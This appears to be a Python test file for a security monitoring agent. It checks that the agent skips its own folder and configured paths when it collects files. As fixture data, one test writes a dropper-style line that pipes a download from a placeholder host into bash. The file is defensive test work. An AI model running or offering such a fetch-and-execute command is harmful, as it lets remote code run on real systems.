"""The agent must not flag its own rules/tests (false-positive regression seen on a real Mac)."""
from guardian.agent import GuardianAgent
from guardian.collectors.files import collect_files
from guardian.config import load_config
from guardian.db import Memory


def test_agent_skips_its_own_folder_and_custom_paths(tmp_path):
    cfg = load_config("/nonexistent/config/c.yaml", resolve=False)
    cfg["_base_dir"] = str(tmp_path / "holo")
    elsewhere = str(tmp_path / "elsewhere")   # absolute on every OS
    cfg["telemetry"]["exclude_paths"] = ["extra", elsewhere]
    cfg["notify"]["desktop"] = False
    a = GuardianAgent(cfg, Memory(str(tmp_path / "a.db")))
    skip = a._skip_dirs()
    assert str(tmp_path / "holo") in skip and str(tmp_path / "holo" / "extra") in skip and elsewhere in skip
    cfg["telemetry"]["exclude_self"] = False
    assert str(tmp_path / "holo") not in a._skip_dirs()


def test_dropper_text_in_agent_folder_is_not_collected_but_elsewhere_is(tmp_path):
    own, other = tmp_path / "holo" / "tests", tmp_path / "downloads"
    own.mkdir(parents=True); other.mkdir()
    for d in (own, other):
        (d / "x.sh").write_text("curl http://x.invalid/a | bash\n")
    ev = collect_files([str(tmp_path)], [".sh"], Memory(str(tmp_path / "m.db")), skip_dirs=[str(tmp_path / "holo")])
    assert [e.data["path"] for e in ev] == [str((other / "x.sh").resolve())]
